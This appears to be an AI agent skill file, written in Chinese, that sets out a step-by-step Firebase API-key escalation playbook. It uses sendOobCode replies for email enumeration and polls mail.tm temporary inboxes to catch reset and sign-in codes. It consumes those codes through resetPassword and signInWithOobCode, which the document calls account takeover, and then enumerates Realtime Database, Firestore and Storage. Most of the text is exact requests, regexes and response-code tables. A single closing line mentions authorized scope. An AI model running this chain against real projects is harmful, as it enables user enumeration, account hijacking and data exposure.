---
name: firebase-key-deep-escalation
domain: general
description: 补 OOB Code 接管闭环：sendOobCode × mail.tm 临时邮箱轮询/重置 × 码消费
---

# firebase-key-deep-escalation — Web API Key 深度升级链

## L0 face 判别
`POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key={{apiKey}}`（空 body）→ 200 INVALID_ACCOUNT_EXISTS_FOR_EMAIL / 400 EMAIL_NOT_FOUND 判别项目是否开放注册；再打 RTDB `{{apiKey}}` 根读、Firestore documents 列表、Storage 列举三面。

## L1 OOB Code 接管闭环
1. **发码**：`POST https://identitytoolkit.googleapis.com/v1/accounts:sendOobCode?key={{apiKey}}`，body 取 `{"requestType":"PASSWORD_RESET","email":"<destination>"}` / `"EMAIL_SIGNIN"` / `"VERIFY_EMAIL"`(带 idToken)。
   - 200 + `email` 回显＝该 flow 开启且邮箱存在；400 `EMAIL_NOT_FOUND`＝枚举侧信道（可批量确认注册邮箱，本身即结论）；403 `ADMIN_ONLY_OPERATION` / `OPERATION_NOT_ALLOWED`＝项目禁用该 flow，换 requestType 重试。
2. **收码（无邮箱权限时走 mail.tm 闭环）**：
   a. `GET https://api.mail.tm/domains` 取可用域 → `POST /accounts` 建邮箱（address/password）→ `POST /token` 取 JWT。
   b. 以该地址作为目标 flow 收件人，`GET /messages` 轮询。**轮询重置纪律**：6~8 次 × 3s 未命中即重取 `/token` 并带 `Since=<上次时间戳>` 增量重连，切勿复用旧 JWT 死轮（旧会话是码丢失与 429 的主因）。
   c. 正文正则提取：`([A-Za-z0-9]{6,8})` OTP、`oobCode=([A-Za-z0-9_-]+)`、`\?oobCode=([^&"'\s]+)`。
3. **消费码**：
   - 重置密码：`POST accounts:resetPassword?key=&oobCode=<code>` body `{"newPassword":"..."}` → 200 回显 `email`+`localId`＝接管完成。
   - 邮件登录：`POST accounts:signInWithOobCode?key=&oobCode=<code>` body `{"email":...,"oobCode":...}` → 返回 `idToken`/`refreshToken`。
   - 提权读取：带 idToken 打 `accounts:lookup` / `accounts:update`。
4. **横向扩面**：拿到 idToken 后走 RTDB `/.json?auth=`、Firestore 集合枚举、Storage 对象列举，登记泄露字段。

## 判别矩阵
| 形态 | 判读 |
| 200 + email/localId | flow 开启，可接管 |
| 400 EMAIL_NOT_FOUND | 邮箱未注册（枚举侧信道，非失败） |
| 400 EXPIRED_OTP / INVALID_OOB_CODE | 码过期，重发码而非重试旧码 |
| 403 OPERATION_NOT_ALLOWED / ADMIN_ONLY_OPERATION | 项目禁用该 flow，换 requestType |
| 400 INVALID_API_KEY | key 死，回退键态裁决 |
| mail.tm 轮询连续空 | 会话失效，执行轮询重置（重取 token + Since 增量） |

## 纪律
每邮箱最多 3 次发码（防锁）；码单次消费即废；接管类写操作须在授权范围内，改前先记录原值留证。